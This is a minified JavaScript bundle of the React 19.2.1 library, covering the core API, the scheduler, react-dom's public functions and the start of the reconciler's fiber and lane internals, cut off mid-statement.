var TE=Object.create;var dc=Object.defineProperty;var wE=Object.getOwnPropertyDescriptor;var ME=Object.getOwnPropertyNames;var zE=Object.getPrototypeOf,_E=Object.prototype.hasOwnProperty;var rx=(x,e)=>()=>(e||x((e={exports:{}}).exports,e),e.exports);var UE=(x,e,t,a)=>{if(e&&typeof e=="object"||typeof e=="function")for(let l of ME(e))!_E.call(x,l)&&l!==t&&dc(x,l,{get:()=>e[l],enumerable:!(a=wE(e,l))||a.enumerable});return x};var Px=(x,e,t)=>(t=x!=null?TE(zE(x)):{},UE(e||!x||!x.__esModule?dc(t,"default",{value:x,enumerable:!0}):t,x));var bc=rx(H=>{"use strict";var hn=Symbol.for("react.transitional.element"),OE=Symbol.for("react.portal"),NE=Symbol.for("react.fragment"),RE=Symbol.for("react.strict_mode"),LE=Symbol.for("react.profiler"),HE=Symbol.for("react.consumer"),GE=Symbol.for("react.context"),jE=Symbol.for("react.forward_ref"),YE=Symbol.for("react.suspense"),PE=Symbol.for("react.memo"),Fc=Symbol.for("react.lazy"),qE=Symbol.for("react.activity"),Cc=Symbol.iterator;function QE(x){return x===null||typeof x!="object"?null:(x=Cc&&x[Cc]||x["@@iterator"],typeof x=="function"?x:null)}var hc={isMounted:function(){return!1},enqueueForceUpdate:function(){},enqueueReplaceState:function(){},enqueueSetState:function(){}},vc=Object.assign,yc={};function je(x,e,t){this.props=x,this.context=e,this.refs=yc,this.updater=t||hc}je.prototype.isReactComponent={};je.prototype.setState=function(x,e){if(typeof x!="object"&&typeof x!="function"&&x!=null)throw Error("takes an object of state variables to update or a function which returns an object of state variables.");this.updater.enqueueSetState(this,x,e,"setState")};je.prototype.forceUpdate=function(x){this.updater.enqueueForceUpdate(this,x,"forceUpdate")};function gc(){}gc.prototype=je.prototype;function vn(x,e,t){this.props=x,this.context=e,this.refs=yc,this.updater=t||hc}var yn=vn.prototype=new gc;yn.constructor=vn;vc(yn,je.prototype);yn.isPureReactComponent=!0;var Ac=Array.isArray;function Fn(){}var a0={H:null,A:null,T:null,S:null},pc=Object.prototype.hasOwnProperty;function gn(x,e,t){var a=t.ref;return{$$typeof:hn,type:x,key:e,ref:a!==void 0?a:null,props:t}}function XE(x,e){return gn(x.type,e,x.props)}function pn(x){return typeof x=="object"&&x!==null&&x.$$typeof===hn}function VE(x){var e={"=":"=0",":":"=2"};return"$"+x.replace(/[=:]/g,function(t){return e[t]})}var Dc=/\/+/g;function mn(x,e){return typeof x=="object"&&x!==null&&x.key!=null?VE(""+x.key):e.toString(36)}function ZE(x){switch(x.status){case"fulfilled":return x.value;case"rejected":throw x.reason;default:switch(typeof x.status=="string"?x.then(Fn,Fn):(x.status="pending",x.then(function(e){x.status==="pending"&&(x.status="fulfilled",x.value=e)},function(e){x.status==="pending"&&(x.status="rejected",x.reason=e)})),x.status){case"fulfilled":return x.value;case"rejected":throw x.reason}}throw x}function Ge(x,e,t,a,l){var n=typeof x;(n==="undefined"||n==="boolean")&&(x=null);var o=!1;if(x===null)o=!0;else switch(n){case"bigint":case"string":case"number":o=!0;break;case"object":switch(x.$$typeof){case hn:case OE:o=!0;break;case Fc:return o=x._init,Ge(o(x._payload),e,t,a,l)}}if(o)return l=l(x),o=a===""?"."+mn(x,0):a,Ac(l)?(t="",o!=null&&(t=o.replace(Dc,"$&/")+"/"),Ge(l,e,t,"",function(r){return r})):l!=null&&(pn(l)&&(l=XE(l,t+(l.key==null||x&&x.key===l.key?"":(""+l.key).replace(Dc,"$&/")+"/")+o)),e.push(l)),1;o=0;var c=a===""?".":a+":";if(Ac(x))for(var i=0;i<x.length;i++)a=x[i],n=c+mn(a,i),o+=Ge(a,e,t,n,l);else if(i=QE(x),typeof i=="function")for(x=i.call(x),i=0;!(a=x.next()).done;)a=a.value,n=c+mn(a,i++),o+=Ge(a,e,t,n,l);else if(n==="object"){if(typeof x.then=="function")return Ge(ZE(x),e,t,a,l);throw e=String(x),Error("Objects are not valid as a React child (found: "+(e==="[object Object]"?"object with keys {"+Object.keys(x).join(", ")+"}":e)+"). If you meant to render a collection of children, use an array instead.")}return o}function ja(x,e,t){if(x==null)return x;var a=[],l=0;return Ge(x,a,"","",function(n){return e.call(t,n,l++)}),a}function KE(x){if(x._status===-1){var e=x._result;e=e(),e.then(function(t){(x._status===0||x._status===-1)&&(x._status=1,x._result=t)},function(t){(x._status===0||x._status===-1)&&(x._status=2,x._result=t)}),x._status===-1&&(x._status=0,x._result=e)}if(x._status===1)return x._result.default;throw x._result}var mc=typeof reportError=="function"?reportError:function(x){if(typeof window=="object"&&typeof window.ErrorEvent=="function"){var e=new window.ErrorEvent("error",{bubbles:!0,cancelable:!0,message:typeof x=="object"&&x!==null&&typeof x.message=="string"?String(x.message):String(x),error:x});if(!window.dispatchEvent(e))return}else if(typeof process=="object"&&typeof process.emit=="function"){process.emit("uncaughtException",x);return}console.error(x)},JE={map:ja,forEach:function(x,e,t){ja(x,function(){e.apply(this,arguments)},t)},count:function(x){var e=0;return ja(x,function(){e++}),e},toArray:function(x){return ja(x,function(e){return e})||[]},only:function(x){if(!pn(x))throw Error("React.Children.only expected to receive a single React element child.");return x}};H.Activity=qE;H.Children=JE;H.Component=je;H.Fragment=NE;H.Profiler=LE;H.PureComponent=vn;H.StrictMode=RE;H.Suspense=YE;H.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE=a0;H.__COMPILER_RUNTIME={__proto__:null,c:function(x){return a0.H.useMemoCache(x)}};H.cache=function(x){return function(){return x.apply(null,arguments)}};H.cacheSignal=function(){return null};H.cloneElement=function(x,e,t){if(x==null)throw Error("The argument must be a React element, but you passed "+x+".");var a=vc({},x.props),l=x.key;if(e!=null)for(n in e.key!==void 0&&(l=""+e.key),e)!pc.call(e,n)||n==="key"||n==="__self"||n==="__source"||n==="ref"&&e.ref===void 0||(a[n]=e[n]);var n=arguments.length-2;if(n===1)a.children=t;else if(1<n){for(var o=Array(n),c=0;c<n;c++)o[c]=arguments[c+2];a.children=o}return gn(x.type,l,a)};H.createContext=function(x){return x={$$typeof:GE,_currentValue:x,_currentValue2:x,_threadCount:0,Provider:null,Consumer:null},x.Provider=x,x.Consumer={$$typeof:HE,_context:x},x};H.createElement=function(x,e,t){var a,l={},n=null;if(e!=null)for(a in e.key!==void 0&&(n=""+e.key),e)pc.call(e,a)&&a!=="key"&&a!=="__self"&&a!=="__source"&&(l[a]=e[a]);var o=arguments.length-2;if(o===1)l.children=t;else if(1<o){for(var c=Array(o),i=0;i<o;i++)c[i]=arguments[i+2];l.children=c}if(x&&x.defaultProps)for(a in o=x.defaultProps,o)l[a]===void 0&&(l[a]=o[a]);return gn(x,n,l)};H.createRef=function(){return{current:null}};H.forwardRef=function(x){return{$$typeof:jE,render:x}};H.isValidElement=pn;H.lazy=function(x){return{$$typeof:Fc,_payload:{_status:-1,_result:x},_init:KE}};H.memo=function(x,e){return{$$typeof:PE,type:x,compare:e===void 0?null:e}};H.startTransition=function(x){var e=a0.T,t={};a0.T=t;try{var a=x(),l=a0.S;l!==null&&l(t,a),typeof a=="object"&&a!==null&&typeof a.then=="function"&&a.then(Fn,mc)}catch(n){mc(n)}finally{e!==null&&t.types!==null&&(e.types=t.types),a0.T=e}};H.unstable_useCacheRefresh=function(){return a0.H.useCacheRefresh()};H.use=function(x){return a0.H.use(x)};H.useActionState=function(x,e,t){return a0.H.useActionState(x,e,t)};H.useCallback=function(x,e){return a0.H.useCallback(x,e)};H.useContext=function(x){return a0.H.useContext(x)};H.useDebugValue=function(){};H.useDeferredValue=function(x,e){return a0.H.useDeferredValue(x,e)};H.useEffect=function(x,e){return a0.H.useEffect(x,e)};H.useEffectEvent=function(x){return a0.H.useEffectEvent(x)};H.useId=function(){return a0.H.useId()};H.useImperativeHandle=function(x,e,t){return a0.H.useImperativeHandle(x,e,t)};H.useInsertionEffect=function(x,e){return a0.H.useInsertionEffect(x,e)};H.useLayoutEffect=function(x,e){return a0.H.useLayoutEffect(x,e)};H.useMemo=function(x,e){return a0.H.useMemo(x,e)};H.useOptimistic=function(x,e){return a0.H.useOptimistic(x,e)};H.useReducer=function(x,e,t){return a0.H.useReducer(x,e,t)};H.useRef=function(x){return a0.H.useRef(x)};H.useState=function(x){return a0.H.useState(x)};H.useSyncExternalStore=function(x,e,t){return a0.H.useSyncExternalStore(x,e,t)};H.useTransition=function(){return a0.H.useTransition()};H.version="19.2.1"});var Ot=rx((c7,Sc)=>{"use strict";Sc.exports=bc()});var Rc=rx(c0=>{"use strict";function Tn(x,e){var t=x.length;x.push(e);x:for(;0<t;){var a=t-1>>>1,l=x[a];if(0<Ya(l,e))x[a]=e,x[t]=l,t=a;else break x}}function Cx(x){return x.length===0?null:x[0]}function qa(x){if(x.length===0)return null;var e=x[0],t=x.pop();if(t!==e){x[0]=t;x:for(var a=0,l=x.length,n=l>>>1;a<n;){var o=2*(a+1)-1,c=x[o],i=o+1,r=x[i];if(0>Ya(c,t))i<l&&0>Ya(r,c)?(x[a]=r,x[i]=t,a=i):(x[a]=c,x[o]=t,a=o);else if(i<l&&0>Ya(r,t))x[a]=r,x[i]=t,a=i;else break x}}return e}function Ya(x,e){var t=x.sortIndex-e.sortIndex;return t!==0?t:x.id-e.id}c0.unstable_now=void 0;typeof performance=="object"&&typeof performance.now=="function"?(kc=performance,c0.unstable_now=function(){return kc.now()}):(bn=Date,Tc=bn.now(),c0.unstable_now=function(){return bn.now()-Tc});var kc,bn,Tc,yx=[],qx=[],$E=1,I0=null,w0=3,wn=!1,Nt=!1,Rt=!1,Mn=!1,zc=typeof setTimeout=="function"?setTimeout:null,_c=typeof clearTimeout=="function"?clearTimeout:null,wc=typeof setImmediate<"u"?setImmediate:null;function Pa(x){for(var e=Cx(qx);e!==null;){if(e.callback===null)qa(qx);else if(e.startTime<=x)qa(qx),e.sortIndex=e.expirationTime,Tn(yx,e);else break;e=Cx(qx)}}function zn(x){if(Rt=!1,Pa(x),!Nt)if(Cx(yx)!==null)Nt=!0,Pe||(Pe=!0,Ye());else{var e=Cx(qx);e!==null&&_n(zn,e.startTime-x)}}var Pe=!1,Lt=-1,Uc=5,Oc=-1;function Nc(){return Mn?!0:!(c0.unstable_now()-Oc<Uc)}function Sn(){if(Mn=!1,Pe){var x=c0.unstable_now();Oc=x;var e=!0;try{x:{Nt=!1,Rt&&(Rt=!1,_c(Lt),Lt=-1),wn=!0;var t=w0;try{e:{for(Pa(x),I0=Cx(yx);I0!==null&&!(I0.expirationTime>x&&Nc());){var a=I0.callback;if(typeof a=="function"){I0.callback=null,w0=I0.priorityLevel;var l=a(I0.expirationTime<=x);if(x=c0.unstable_now(),typeof l=="function"){I0.callback=l,Pa(x),e=!0;break e}I0===Cx(yx)&&qa(yx),Pa(x)}else qa(yx);I0=Cx(yx)}if(I0!==null)e=!0;else{var n=Cx(qx);n!==null&&_n(zn,n.startTime-x),e=!1}}break x}finally{I0=null,w0=t,wn=!1}e=void 0}}finally{e?Ye():Pe=!1}}}var Ye;typeof wc=="function"?Ye=function(){wc(Sn)}:typeof MessageChannel<"u"?(kn=new MessageChannel,Mc=kn.port2,kn.port1.onmessage=Sn,Ye=function(){Mc.postMessage(null)}):Ye=function(){zc(Sn,0)};var kn,Mc;function _n(x,e){Lt=zc(function(){x(c0.unstable_now())},e)}c0.unstable_IdlePriority=5;c0.unstable_ImmediatePriority=1;c0.unstable_LowPriority=4;c0.unstable_NormalPriority=3;c0.unstable_Profiling=null;c0.unstable_UserBlockingPriority=2;c0.unstable_cancelCallback=function(x){x.callback=null};c0.unstable_forceFrameRate=function(x){0>x||125<x?console.error("forceFrameRate takes a positive int between 0 and 125, forcing frame rates higher than 125 fps is not supported"):Uc=0<x?Math.floor(1e3/x):5};c0.unstable_getCurrentPriorityLevel=function(){return w0};c0.unstable_next=function(x){switch(w0){case 1:case 2:case 3:var e=3;break;default:e=w0}var t=w0;w0=e;try{return x()}finally{w0=t}};c0.unstable_requestPaint=function(){Mn=!0};c0.unstable_runWithPriority=function(x,e){switch(x){case 1:case 2:case 3:case 4:case 5:break;default:x=3}var t=w0;w0=x;try{return e()}finally{w0=t}};c0.unstable_scheduleCallback=function(x,e,t){var a=c0.unstable_now();switch(typeof t=="object"&&t!==null?(t=t.delay,t=typeof t=="number"&&0<t?a+t:a):t=a,x){case 1:var l=-1;break;case 2:l=250;break;case 5:l=1073741823;break;case 4:l=1e4;break;default:l=5e3}return l=t+l,x={id:$E++,callback:e,priorityLevel:x,startTime:t,expirationTime:l,sortIndex:-1},t>a?(x.sortIndex=t,Tn(qx,x),Cx(yx)===null&&x===Cx(qx)&&(Rt?(_c(Lt),Lt=-1):Rt=!0,_n(zn,t-a))):(x.sortIndex=l,Tn(yx,x),Nt||wn||(Nt=!0,Pe||(Pe=!0,Ye()))),x};c0.unstable_shouldYield=Nc;c0.unstable_wrapCallback=function(x){var e=w0;return function(){var t=w0;w0=e;try{return x.apply(this,arguments)}finally{w0=t}}}});var Hc=rx((u7,Lc)=>{"use strict";Lc.exports=Rc()});var jc=rx(z0=>{"use strict";var WE=Ot();function Gc(x){var e="https://react.dev/errors/"+x;if(1<arguments.length){e+="?args[]="+encodeURIComponent(arguments[1]);for(var t=2;t<arguments.length;t++)e+="&args[]="+encodeURIComponent(arguments[t])}return"Minified React error #"+x+"; visit "+e+" for the full message or use the non-minified dev environment for full errors and additional helpful warnings."}function Qx(){}var M0={d:{f:Qx,r:function(){throw Error(Gc(522))},D:Qx,C:Qx,L:Qx,m:Qx,X:Qx,S:Qx,M:Qx},p:0,findDOMNode:null},IE=Symbol.for("react.portal");function xs(x,e,t){var a=3<arguments.length&&arguments[3]!==void 0?arguments[3]:null;return{$$typeof:IE,key:a==null?null:""+a,children:x,containerInfo:e,implementation:t}}var Ht=WE.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE;function Qa(x,e){if(x==="font")return"";if(typeof e=="string")return e==="use-credentials"?e:""}z0.__DOM_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE=M0;z0.createPortal=function(x,e){var t=2<arguments.length&&arguments[2]!==void 0?arguments[2]:null;if(!e||e.nodeType!==1&&e.nodeType!==9&&e.nodeType!==11)throw Error(Gc(299));return xs(x,e,null,t)};z0.flushSync=function(x){var e=Ht.T,t=M0.p;try{if(Ht.T=null,M0.p=2,x)return x()}finally{Ht.T=e,M0.p=t,M0.d.f()}};z0.preconnect=function(x,e){typeof x=="string"&&(e?(e=e.crossOrigin,e=typeof e=="string"?e==="use-credentials"?e:"":void 0):e=null,M0.d.C(x,e))};z0.prefetchDNS=function(x){typeof x=="string"&&M0.d.D(x)};z0.preinit=function(x,e){if(typeof x=="string"&&e&&typeof e.as=="string"){var t=e.as,a=Qa(t,e.crossOrigin),l=typeof e.integrity=="string"?e.integrity:void 0,n=typeof e.fetchPriority=="string"?e.fetchPriority:void 0;t==="style"?M0.d.S(x,typeof e.precedence=="string"?e.precedence:void 0,{crossOrigin:a,integrity:l,fetchPriority:n}):t==="script"&&M0.d.X(x,{crossOrigin:a,integrity:l,fetchPriority:n,nonce:typeof e.nonce=="string"?e.nonce:void 0})}};z0.preinitModule=function(x,e){if(typeof x=="string")if(typeof e=="object"&&e!==null){if(e.as==null||e.as==="script"){var t=Qa(e.as,e.crossOrigin);M0.d.M(x,{crossOrigin:t,integrity:typeof e.integrity=="string"?e.integrity:void 0,nonce:typeof e.nonce=="string"?e.nonce:void 0})}}else e==null&&M0.d.M(x)};z0.preload=function(x,e){if(typeof x=="string"&&typeof e=="object"&&e!==null&&typeof e.as=="string"){var t=e.as,a=Qa(t,e.crossOrigin);M0.d.L(x,t,{crossOrigin:a,integrity:typeof e.integrity=="string"?e.integrity:void 0,nonce:typeof e.nonce=="string"?e.nonce:void 0,type:typeof e.type=="string"?e.type:void 0,fetchPriority:typeof e.fetchPriority=="string"?e.fetchPriority:void 0,referrerPolicy:typeof e.referrerPolicy=="string"?e.referrerPolicy:void 0,imageSrcSet:typeof e.imageSrcSet=="string"?e.imageSrcSet:void 0,imageSizes:typeof e.imageSizes=="string"?e.imageSizes:void 0,media:typeof e.media=="string"?e.media:void 0})}};z0.preloadModule=function(x,e){if(typeof x=="string")if(e){var t=Qa(e.as,e.crossOrigin);M0.d.m(x,{as:typeof e.as=="string"&&e.as!=="script"?e.as:void 0,crossOrigin:t,integrity:typeof e.integrity=="string"?e.integrity:void 0})}else M0.d.m(x)};z0.requestFormReset=function(x){M0.d.r(x)};z0.unstable_batchedUpdates=function(x,e){return x(e)};z0.useFormState=function(x,e,t){return Ht.H.useFormState(x,e,t)};z0.useFormStatus=function(){return Ht.H.useHostTransitionStatus()};z0.version="19.2.1"});var qc=rx((E7,Pc)=>{"use strict";function Yc(){if(!(typeof __REACT_DEVTOOLS_GLOBAL_HOOK__>"u"||typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE!="function"))try{__REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(Yc)}catch(x){console.error(x)}}Yc(),Pc.exports=jc()});var tE=rx(An=>{"use strict";var F0=Hc(),Ci=Ot(),es=qc();function b(x){var e="https://react.dev/errors/"+x;if(1<arguments.length){e+="?args[]="+encodeURIComponent(arguments[1]);for(var t=2;t<arguments.length;t++)e+="&args[]="+encodeURIComponent(arguments[t])}return"Minified React error #"+x+"; visit "+e+" for the full message or use the non-minified dev environment for full errors and additional helpful warnings."}function Ai(x){return!(!x||x.nodeType!==1&&x.nodeType!==9&&x.nodeType!==11)}function pa(x){var e=x,t=x;if(x.alternate)for(;e.return;)e=e.return;else{x=e;do e=x,(e.flags&4098)!==0&&(t=e.return),x=e.return;while(x)}return e.tag===3?t:null}function Di(x){if(x.tag===13){var e=x.memoizedState;if(e===null&&(x=x.alternate,x!==null&&(e=x.memoizedState)),e!==null)return e.dehydrated}return null}function mi(x){if(x.tag===31){var e=x.memoizedState;if(e===null&&(x=x.alternate,x!==null&&(e=x.memoizedState)),e!==null)return e.dehydrated}return null}function Qc(x){if(pa(x)!==x)throw Error(b(188))}function ts(x){var e=x.alternate;if(!e){if(e=pa(x),e===null)throw Error(b(188));return e!==x?null:x}for(var t=x,a=e;;){var l=t.return;if(l===null)break;var n=l.alternate;if(n===null){if(a=l.return,a!==null){t=a;continue}break}if(l.child===n.child){for(n=l.child;n;){if(n===t)return Qc(l),x;if(n===a)return Qc(l),e;n=n.sibling}throw Error(b(188))}if(t.return!==a.return)t=l,a=n;else{for(var o=!1,c=l.child;c;){if(c===t){o=!0,t=l,a=n;break}if(c===a){o=!0,a=l,t=n;break}c=c.sibling}if(!o){for(c=n.child;c;){if(c===t){o=!0,t=n,a=l;break}if(c===a){o=!0,a=n,t=l;break}c=c.sibling}if(!o)throw Error(b(189))}}if(t.alternate!==a)throw Error(b(190))}if(t.tag!==3)throw Error(b(188));return t.stateNode.current===t?x:e}function Fi(x){var e=x.tag;if(e===5||e===26||e===27||e===6)return x;for(x=x.child;x!==null;){if(e=Fi(x),e!==null)return e;x=x.sibling}return null}var o0=Object.assign,as=Symbol.for("react.element"),Xa=Symbol.for("react.transitional.element"),Vt=Symbol.for("react.portal"),Ke=Symbol.for("react.fragment"),hi=Symbol.for("react.strict_mode"),f9=Symbol.for("react.profiler"),vi=Symbol.for("react.consumer"),Mx=Symbol.for("react.context"),io=Symbol.for("react.forward_ref"),B9=Symbol.for("react.suspense"),d9=Symbol.for("react.suspense_list"),uo=Symbol.for("react.memo"),Xx=Symbol.for("react.lazy");Symbol.for("react.scope");var C9=Symbol.for("react.activity");Symbol.for("react.legacy_hidden");Symbol.for("react.tracing_marker");var ls=Symbol.for("react.memo_cache_sentinel");Symbol.for("react.view_transition");var Xc=Symbol.iterator;function Gt(x){return x===null||typeof x!="object"?null:(x=Xc&&x[Xc]||x["@@iterator"],typeof x=="function"?x:null)}var ns=Symbol.for("react.client.reference");function A9(x){if(x==null)return null;if(typeof x=="function")return x.$$typeof===ns?null:x.displayName||x.name||null;if(typeof x=="string")return x;switch(x){case Ke:return"Fragment";case f9:return"Profiler";case hi:return"StrictMode";case B9:return"Suspense";case d9:return"SuspenseList";case C9:return"Activity"}if(typeof x=="object")switch(x.$$typeof){case Vt:return"Portal";case Mx:return x.displayName||"Context";case vi:return(x._context.displayName||"Context")+".Consumer";case io:var e=x.render;return x=x.displayName,x||(x=e.displayName||e.name||"",x=x!==""?"ForwardRef("+x+")":"ForwardRef"),x;case uo:return e=x.displayName||null,e!==null?e:A9(x.type)||"Memo";case Xx:e=x._payload,x=x._init;try{return A9(x(e))}catch{}}return null}var Zt=Array.isArray,L=Ci.__CLIENT_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE,J=es.__DOM_INTERNALS_DO_NOT_USE_OR_WARN_USERS_THEY_CANNOT_UPGRADE,ge={pending:!1,data:null,method:null,action:null},D9=[],Je=-1;function hx(x){return{current:x}}function y0(x){0>Je||(x.current=D9[Je],D9[Je]=null,Je--)}function t0(x,e){Je++,D9[Je]=x.current,x.current=e}var Fx=hx(null),Ea=hx(null),ae=hx(null),pl=hx(null);function bl(x,e){switch(t0(ae,e),t0(Ea,x),t0(Fx,null),e.nodeType){case 9:case 11:x=(x=e.documentElement)&&(x=x.namespaceURI)?I8(x):0;break;default:if(x=e.tagName,e=e.namespaceURI)e=I8(e),x=Yr(e,x);else switch(x){case"svg":x=1;break;case"math":x=2;break;default:x=0}}y0(Fx),t0(Fx,x)}function Bt(){y0(Fx),y0(Ea),y0(ae)}function m9(x){x.memoizedState!==null&&t0(pl,x);var e=Fx.current,t=Yr(e,x.type);e!==t&&(t0(Ea,x),t0(Fx,t))}function Sl(x){Ea.current===x&&(y0(Fx),y0(Ea)),pl.current===x&&(y0(pl),va._currentValue=ge)}var Un,Vc;function Fe(x){if(Un===void 0)try{throw Error()}catch(t){var e=t.stack.trim().match(/\n( *(at )?)/);Un=e&&e[1]||"",Vc=-1<t.stack.indexOf(`
    at`)?" (<anonymous>)":-1<t.stack.indexOf("@")?"@unknown:0:0":""}return`
`+Un+x+Vc}var On=!1;function Nn(x,e){if(!x||On)return"";On=!0;var t=Error.prepareStackTrace;Error.prepareStackTrace=void 0;try{var a={DetermineComponentFrameRoot:function(){try{if(e){var C=function(){throw Error()};if(Object.defineProperty(C.prototype,"props",{set:function(){throw Error()}}),typeof Reflect=="object"&&Reflect.construct){try{Reflect.construct(C,[])}catch(A){var f=A}Reflect.construct(x,[],C)}else{try{C.call()}catch(A){f=A}x.call(C.prototype)}}else{try{throw Error()}catch(A){f=A}(C=x())&&typeof C.catch=="function"&&C.catch(function(){})}}catch(A){if(A&&f&&typeof A.stack=="string")return[A.stack,f.stack]}return[null,null]}};a.DetermineComponentFrameRoot.displayName="DetermineComponentFrameRoot";var l=Object.getOwnPropertyDescriptor(a.DetermineComponentFrameRoot,"name");l&&l.configurable&&Object.defineProperty(a.DetermineComponentFrameRoot,"name",{value:"DetermineComponentFrameRoot"});var n=a.DetermineComponentFrameRoot(),o=n[0],c=n[1];if(o&&c){var i=o.split(`
`),r=c.split(`
`);for(l=a=0;a<i.length&&!i[a].includes("DetermineComponentFrameRoot");)a++;for(;l<r.length&&!r[l].includes("DetermineComponentFrameRoot");)l++;if(a===i.length||l===r.length)for(a=i.length-1,l=r.length-1;1<=a&&0<=l&&i[a]!==r[l];)l--;for(;1<=a&&0<=l;a--,l--)if(i[a]!==r[l]){if(a!==1||l!==1)do if(a--,l--,0>l||i[a]!==r[l]){var d=`
`+i[a].replace(" at new "," at ");return x.displayName&&d.includes("<anonymous>")&&(d=d.replace("<anonymous>",x.displayName)),d}while(1<=a&&0<=l);break}}}finally{On=!1,Error.prepareStackTrace=t}return(t=x?x.displayName||x.name:"")?Fe(t):""}function os(x,e){switch(x.tag){case 26:case 27:case 5:return Fe(x.type);case 16:return Fe("Lazy");case 13:return x.child!==e&&e!==null?Fe("Suspense Fallback"):Fe("Suspense");case 19:return Fe("SuspenseList");case 0:case 15:return Nn(x.type,!1);case 11:return Nn(x.type.render,!1);case 1:return Nn(x.type,!0);case 31:return Fe("Activity");default:return""}}function Zc(x){try{var e="",t=null;do e+=os(x,t),t=x,x=x.return;while(x);return e}catch(a){return`
Error generating stack: `+a.message+`
`+a.stack}}var F9=Object.prototype.hasOwnProperty,ro=F0.unstable_scheduleCallback,Rn=F0.unstable_cancelCallback,cs=F0.unstable_shouldYield,is=F0.unstable_requestPaint,X0=F0.unstable_now,us=F0.unstable_getCurrentPriorityLevel,yi=F0.unstable_ImmediatePriority,gi=F0.unstable_UserBlockingPriority,kl=F0.unstable_NormalPriority,rs=F0.unstable_LowPriority,pi=F0.unstable_IdlePriority,Es=F0.log,ss=F0.unstable_setDisableYieldValue,ba=null,V0=null;function Wx(x){if(typeof Es=="function"&&ss(x),V0&&typeof V0.setStrictMode=="function")try{V0.setStrictMode(ba,x)}catch{}}var Z0=Math.clz32?Math.clz32:ds,fs=Math.log,Bs=Math.LN2;function ds(x){return x>>>=0,x===0?32:31-(fs(x)/Bs|0)|0}var Va=256,Za=262144,Ka=4194304;function he(x){var e=x&42;if(e!==0)return e;switch(x&-x){case 1:return 1;case 2:return 2;case 4:return 4;case 8:return 8;case 16:return 16;case 32:return 32;case 64:return 64;case 128:return 128;case 256:case 512:case 1024:case 2048:case 4096:case 8192:case 16384:case 32768:case 65536:case 131072:return x&261888;case 262144:case 524288:case 1048576:case 2097152:return x&3932160;case 4194304:case 8388608:case 16777216:case 33554432:return x&62914560;case 67108864:return 67108864;case 134217728:return 134217728;case 268435456:return 268435456;case 536870912:return 536870912;case 1073741824:return 0;default:return x}}function xn(x,e,t){var a=x.pendingLanes;if(a===0)return 0;var l=0,n=x.suspendedLanes,o=x.pingedLanes;x=x.warmLanes;var c=a&134217727;return c!==0?(a=c&~n,a!==0?l=he(a):(o&=c,o!==0?l=he(o):t||(t=c&~x,t!==0&&(l=he(t))))):(c=a&~n,c!==0?l=he(c):o!==0?l=he(o):t||(t=a&~x,t!==0&&(l=he(t)))),l===0?0:e!==0&&e!==l&&(e&n)===0&&(n=l&-l,t=e&-e,n>=t||n===32&&(t&4194048)!==0)?e:l}function Sa(x,e){return(x.pendingLanes&~(x.suspendedLanes&~x.pingedLanes)&e)===0}function Cs(x,e){switch(x){case 1:case 2:case 4:case 8:case 64:return e+250;case 16:case 32:case 128:case 256:case 512:case 1024:case 2048:case 4096:case 8192:case 16384:case 32768:case 65536:case 131072:case 262144:case 524288:case 1048576:case 2097152:return e+5e3;case 4194304:case 8388608:case 16777216:case 33554432:return-1;case 67108864:case 134217728:case 268435456:case 536870912:case 1073741824:return-1;default:return-1}}function bi(){var x=Ka;return Ka<<=1,(Ka&62914560)===0&&(Ka=4194304),x}function Ln(x){for(var e=[],t=0;31>t;t++)e.push(x);return e}function ka(x,e){x.pendingLanes|=e,e!==268435456&&(x.suspendedLanes=0,x.pingedLanes=0,x.warmLanes=0)}function As(x,e,t,a,l,n){var o=x.pendingLanes;x.pendingLanes=t,x.suspendedLanes=0,x.pingedLanes=0,x.warmLanes=0,x.expiredLanes&=t,x.entangledLanes&=t,x.errorRecoveryDisabledLanes&=t,x.shellSuspendCounter=0;var c=x.entanglements,i=x.expirationTimes,r=x.hiddenUpdates;for(t=o&~t;0<t;){var d=31-Z0(t),C=1<<d;c[d]=0,i[d]=-1;var f=r[d];if(f!==null)for(r[d]=null,d=0;d<f.length;d++){var A=f[d];A!==null&&(A.lane&=-536870913)}t&=~C}a!==0&&Si(x,a,0),n!==0&&l===0&&x.tag!==0&&(x.suspendedLanes|=n&~(o&~e))}function Si(x,e,t){x.pendingLanes|=e,x.suspendedLanes&=~e;var a=31-Z0(e);x.entangledLanes|=e,x.entanglements[a]=x.entanglements[a]|1073741824|t&261930}function ki(x,e){var t=x.entangledLanes|=e;for(x=x.entanglements;t;){var a=31-Z0(t),l=1<<a;l&e|x[a]&e&&(x[a]|=e),t&=~l}}function Ti(x,e){var t=e&-e;return t=(t&42)!==0?1:Eo(t),(t&(x.suspendedLanes|e))!==0?0:t}function Eo(x){switch(x){case 2:x=1;break;case 8:x=4;break;case 32:x=16;break;case 256:case 512:case 1024:case 2048:case 4096:case 8192:case 16384:case 32768:case 65536:case 131072:case 262144:case 524288:case 1048576:case 2097152:case 4194304:case 8388608:case 16777216:case 33554432:x=128;break;case 268435456:x=134217728;break;default:x=0}return x}function so(x){return x&=-x,2<x?8<x?(x&134217727)!==0?32:268435456:8:2}function wi(){var x=J.p;return x!==0?x:(x=window.event,x===void 0?32:Ir(x.type))}function Kc(x,e){var t=J.p;try{return J.p=x,e()}finally{J.p=t}}var Ce=Math.random().toString(36).slice(2),p0="__reactFiber$"+Ce,G0="__reactProps$"+Ce,pt="__reactContainer$"+Ce,h9="__reactEvents$"+Ce,Ds="__reactListeners$"+Ce,ms="__reactHandles$"+Ce,Jc="__reactResources$"+Ce,Ta="__reactMarker$"+Ce;function fo(x){delete x[p0],delete x[G0],delete x[h9],delete x[Ds],delete x[ms]}function $e(x){var e=x[p0];if(e)return e;for(var t=x.parentNode;t;){if(e=t[pt]||t[p0]){if(t=e.alternate,e.child!==null||t!==null&&t.child!==null)for(x=li(x);x!==null;){if(t=x[p0])return t;x=li(x)}return e}x=t,t=x.parentNode}return null}function bt(x){if(x=x[p0]||x[pt]){var e=x.tag;if(e===5||e===6||e===13||e===31||e===26||e===27||e===3)return x}return null}function Kt(x){var e=x.tag;if(e===5||e===26||e===27||e===6)return x.stateNode;throw Error(b(33))}function ct(x){var e=x[Jc];return e||(e=x[Jc]={hoistableStyles:new Map,hoistableScripts:new Map}),e}function v0(x){x[Ta]=!0}var Mi=new Set,zi={};function 